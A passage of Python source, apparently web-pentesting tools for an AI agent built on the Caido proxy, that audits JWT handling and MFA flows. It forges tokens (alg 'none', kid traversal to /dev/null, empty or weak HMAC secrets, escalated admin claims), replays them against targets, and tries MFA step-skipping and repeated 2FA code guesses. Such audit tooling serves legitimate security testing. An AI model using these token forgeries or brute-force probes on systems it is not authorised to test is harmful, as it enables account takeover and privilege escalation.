                if hk.lower() == header_name.lower():
                    target_header_key = hk
                    val = hv.strip()
                    if val.lower().startswith("bearer "):
                        token_to_test = val[7:].strip()
                    else:
                        m = _JWT_RE.search(val)
                        if m:
                            token_to_test = m.group(0)
                    if token_to_test:
                        jwt_location = "header"
                        break

            # Check cookies if not in headers
            if not token_to_test and "cookie" in (k.lower() for k in components.get("headers") or {}):
                cookie_str = next(
                    v for k, v in components.get("headers", {}).items() if k.lower() == "cookie"
                )
                m = _JWT_RE.search(cookie_str)
                if m:
                    token_to_test = m.group(0)
                    jwt_location = "cookie"

        if not token_to_test:
            return {
                "success": False,
                "error": f"No valid JWT found in request {request_id} (checked header '{header_name}' and cookies).",
            }

        parts = token_to_test.split(".")
        if len(parts) < 2:
            return {
                "success": False,
                "error": f"Invalid JWT structure: expected at least 2 dot-separated segments, got {len(parts)}.",
            }

        hdr = _b64url_decode_json(parts[0]) or {}
        payload = _b64url_decode_json(parts[1]) or {}
        if not hdr or not payload:
            return {"success": False, "error": "Failed to base64url decode JWT header or payload."}

        # Build escalated payload
        escalated_payload = dict(payload)
        for priv_key in ("role", "roles", "user_role", "group", "type"):
            if priv_key in escalated_payload:
                escalated_payload[priv_key] = target_role
        if "role" not in escalated_payload:
            escalated_payload["role"] = target_role
        for bool_key in ("admin", "is_admin", "is_superuser", "root", "email_verified"):
            escalated_payload[bool_key] = True
        escalated_payload["permissions"] = [target_role, "admin", "superuser", "*"]

        # Build candidate attack tokens
        candidates: list[dict[str, Any]] = [
            {
                "strategy": "alg_none_stripped",
                "description": "Algorithm 'none' with signature stripped",
                "token": f"{_b64url_encode_json({'alg': 'none', 'typ': 'JWT'})}.{_b64url_encode_json(payload)}.",
            },
            {
                "strategy": "alg_None_capitalized",
                "description": "Algorithm 'None' (case variation) with signature stripped",
                "token": f"{_b64url_encode_json({'alg': 'None', 'typ': 'JWT'})}.{_b64url_encode_json(payload)}.",
            },
            {
                "strategy": "alg_none_privilege_escalation",
                "description": f"Algorithm 'none' with elevated privilege payload (role={target_role})",
                "token": f"{_b64url_encode_json({'alg': 'none', 'typ': 'JWT'})}.{_b64url_encode_json(escalated_payload)}.",
            },
            {
                "strategy": "kid_dev_null_traversal",
                "description": "KID header path traversal to /dev/null with empty HMAC secret",
                "token": _sign_jwt_hs256(
                    {"alg": "HS256", "typ": "JWT", "kid": "/dev/null"},
                    escalated_payload,
                    b"",
                ),
            },
            {
                "strategy": "kid_relative_traversal",
                "description": "KID header traversal (../../dev/null) with empty HMAC secret",
                "token": _sign_jwt_hs256(
                    {"alg": "HS256", "typ": "JWT", "kid": "../../dev/null"},
                    escalated_payload,
                    b"",
                ),
            },
            {
                "strategy": "empty_hmac_secret",
                "description": "Signed with HMAC-SHA256 using empty/blank secret",
                "token": _sign_jwt_hs256(
                    {"alg": "HS256", "typ": "JWT"},
                    escalated_payload,
                    b"",
                ),
            },
            {
                "strategy": "weak_hmac_secret_default",
                "description": "Signed with HMAC-SHA256 using weak secret 'secret'",
                "token": _sign_jwt_hs256(
                    {"alg": "HS256", "typ": "JWT"},
                    escalated_payload,
                    b"secret",
                ),
            },
        ]

        probes: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []
        exchange_ids: list[str] = []

        for cand in candidates:
            cand_token = cand["token"]
            strat = cand["strategy"]
            hdrs = dict(components["headers"])

            if jwt_location == "header":
                orig_val = hdrs.get(target_header_key, "")
                if "bearer" in orig_val.lower():
                    hdrs[target_header_key] = f"Bearer {cand_token}"
                else:
                    hdrs[target_header_key] = cand_token
            elif jwt_location == "cookie" and "cookie" in (k.lower() for k in hdrs):
                for ck, cv in list(hdrs.items()):
                    if ck.lower() == "cookie":
                        hdrs[ck] = cv.replace(token_to_test, cand_token)

            conn, raw_bytes = caido_api.build_raw_request(
                method=components["method"],
                url=full_url,
                headers=hdrs,
                body=components["body"],
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            st = int(parsed_resp.get("status_code") or 0)
            body_str = str(parsed_resp.get("body") or "")
            probe_rid = replay_res.get("request_id")
            if probe_rid:
                exchange_ids.append(str(probe_rid))

            probes.append(
                {
                    "strategy": strat,
                    "description": cand["description"],
                    "status_code": st,
                    "request_id": probe_rid,
                }
            )

            # Success criteria: server accepted the forged token (HTTP 200..299)
            # and did not respond with 401 Unauthorized / 403 Forbidden / 500 error
            if 200 <= st < 300:
                is_admin_reflected = (
                    target_role in body_str.lower() or "admin" in body_str.lower()
                )
                finding = {
                    "severity": "critical",
                    "type": "jwt_signature_bypass",
                    "strategy": strat,
                    "description": cand["description"],
                    "forged_token": cand_token,
                    "status_code": st,
                    "request_id": probe_rid,
                    "url": full_url,
                    "indicator": (
                        f"JWT Signature Bypass ({strat}): Server accepted forged token with status {st}. "
                        f"{'Elevated role was reflected in response.' if is_admin_reflected else 'Authenticated access granted without signature.'}"
                    ),
                }
                findings.append(finding)
                add_primitive(
                    primitive_type="jwt_authentication_bypass",
                    value=f"{strat} -> status {st}",
                    source_surface=full_url,
                    description=finding["indicator"],
                    http_exchange_id=str(probe_rid) if probe_rid else None,
                )

        return {
            "success": True,
            "url": full_url,
            "target_jwt_header": hdr,
            "probes_executed": len(probes),
            "vulnerable_count": len(findings),
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_jwt_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_jwt_attacks failed: {exc}"})

    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(timeout=120, strict_mode=False)
async def audit_mfa_flow(
    ctx: RunContextWrapper,
    pre_mfa_request_id: str,
    protected_endpoint_url: str,
    verify_request_id: str | None = None,
) -> str:
    """Audit Multi-Factor Authentication (MFA / 2FA) flows for step-skipping and rate-limiting flaws.

    Tests two high-impact MFA vulnerabilities:
    1. Step-Skipping / Forced Browsing: Tests if session cookies or partial tokens issued
       prior to completing MFA verification can directly access post-auth protected endpoints.
    2. Missing Rate Limiting on Code Verification: Tests if the 2FA code submission endpoint
       permits brute-force or high-frequency guesses without rate-limiting (429) or lockout.

    Args:
        ctx: SDK run context.
        pre_mfa_request_id: ID of the login request where primary credentials were submitted
            and the server responded requiring MFA/2FA.
        protected_endpoint_url: URL of an authenticated endpoint (e.g. '/api/v1/user/profile', '/dashboard').
        verify_request_id: Optional Caido request ID of an MFA code verification attempt (e.g. POST code).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _run_mfa_audit(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(
            caido_client, pre_mfa_request_id, part="request"
        )
        if orig is None or orig.request.raw is None:
            return None

        # Extract pre-MFA session cookies and headers from response of pre_mfa_request_id
        # (or the request itself if cookies were set)
        pre_resp = (
            caido_api.parse_raw_response(orig.response.raw)
            if getattr(orig, "response", None) is not None
            else None
        )
        pre_req = caido_api.parse_raw_request(orig.request.raw.decode("utf-8", errors="replace"))

        # Consolidate cookies from Set-Cookie and Cookie header
        session_cookies: dict[str, str] = {}
        for hk, hv in (pre_req.get("headers") or {}).items():
            if hk.lower() == "cookie":
                for part in hv.split(";"):
                    if "=" in part:
                        k, v = part.strip().split("=", 1)
                        session_cookies[k.strip()] = v.strip()

        for hk, hv in ((pre_resp or {}).get("headers") or {}).items():
            if hk.lower() == "set-cookie":
                cookie_lines = hv if isinstance(hv, list) else [hv]
                for cline in cookie_lines:
                    first = str(cline).split(";")[0]
                    if "=" in first:
                        ck, cv = first.strip().split("=", 1)
                        session_cookies[ck.strip()] = cv.strip()

        # Check for bearer tokens in response body
        pre_body = str((pre_resp or {}).get("body") or "")
        token_match = _JWT_RE.search(pre_body)
        pre_auth_header = f"Bearer {token_match.group(0)}" if token_match else None

        exchange_ids: list[str] = []
        findings: list[dict[str, Any]] = []

        # 1. Step-Skipping Test against protected_endpoint_url
        target_headers: dict[str, str] = {
            "Accept": "application/json, text/html, */*",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        }
        if session_cookies:
            target_headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in session_cookies.items())
        if pre_auth_header:
            target_headers["Authorization"] = pre_auth_header

        conn1, raw1 = caido_api.build_raw_request(
            method="GET",
            url=protected_endpoint_url,
            headers=target_headers,
            body="",
        )
        rep1 = await caido_api.replay_send_raw(caido_client, raw=raw1, connection=conn1)
        pr1 = caido_api.parse_raw_response(rep1.get("response_raw")) or {}
        st1 = int(pr1.get("status_code") or 0)
        body1 = str(pr1.get("body") or "")
        rid1 = rep1.get("request_id")
        if rid1:
            exchange_ids.append(str(rid1))

        if 200 <= st1 < 300 and ("login" not in body1.lower() and "mfa" not in body1.lower()):
            finding1 = {
                "severity": "critical",
                "type": "mfa_step_skipping_bypass",
                "status_code": st1,
                "url": protected_endpoint_url,
                "request_id": rid1,
                "indicator": (
                    f"MFA Step-Skipping Bypass confirmed: Protected endpoint '{protected_endpoint_url}' "
                    f"returned HTTP {st1} OK using pre-MFA partial session tokens/cookies without completing 2FA!"
                ),
            }
            findings.append(finding1)
            add_primitive(
                primitive_type="mfa_bypass",
                value=protected_endpoint_url,
                source_surface=protected_endpoint_url,
                description=finding1["indicator"],
                http_exchange_id=str(rid1) if rid1 else None,
            )

        # 2. Rate-Limiting Absence Test on verify_request_id
        rate_limit_audited = False
        if verify_request_id:
            v_orig = await caido_api.get_request_with_client(
                caido_client, verify_request_id, part="request"
            )
            if v_orig is not None and v_orig.request.raw is not None:
                rate_limit_audited = True
                v_raw = v_orig.request.raw.decode("utf-8", errors="replace")
                v_comp = caido_api.parse_raw_request(v_raw)
                v_url = caido_api.full_url_from_components(v_orig.request, v_comp, {})

                failed_count = 0
                has_429 = False
                for i in range(15):
                    dummy_code = f"{i + 1:06d}"
                    mod_body = v_comp["body"] or ""
                    # Replace 6-digit code in body
                    mod_body = re.sub(r"\b\d{6}\b", dummy_code, mod_body)
                    conn_v, raw_v = caido_api.build_raw_request(
                        method=v_comp["method"],
                        url=v_url,
                        headers=v_comp["headers"],
                        body=mod_body,
                    )
                    rep_v = await caido_api.replay_send_raw(
                        caido_client, raw=raw_v, connection=conn_v
                    )
                    pr_v = caido_api.parse_raw_response(rep_v.get("response_raw")) or {}
                    st_v = int(pr_v.get("status_code") or 0)
                    r_id_v = rep_v.get("request_id")
                    if r_id_v:
                        exchange_ids.append(str(r_id_v))
                    if st_v == 429:
                        has_429 = True
                        break
                    if 400 <= st_v < 500:
                        failed_count += 1

                if failed_count >= 15 and not has_429:
                    finding2 = {
                        "severity": "high",
                        "type": "mfa_rate_limit_absence",
                        "attempts_tested": failed_count,
                        "url": v_url,
                        "indicator": (
                            "Missing Rate Limiting on MFA Code Verification: Submitted 15 invalid 2FA codes "
                            "without triggering HTTP 429 Too Many Requests or account lockout."
                        ),
                    }
                    findings.append(finding2)
                    add_primitive(
                        primitive_type="mfa_rate_limit_absence",
                        value="15 attempts -> no 429",
                        source_surface=v_url,
                        description=finding2["indicator"],
                        http_exchange_id=exchange_ids[-1] if exchange_ids else None,
                    )

        return {
            "success": True,
            "protected_endpoint_url": protected_endpoint_url,
            "step_skipping_status": st1,
            "rate_limit_audited": rate_limit_audited,
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_mfa_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_mfa_flow failed: {exc}"})

    return json.dumps(res, ensure_ascii=False, default=str)
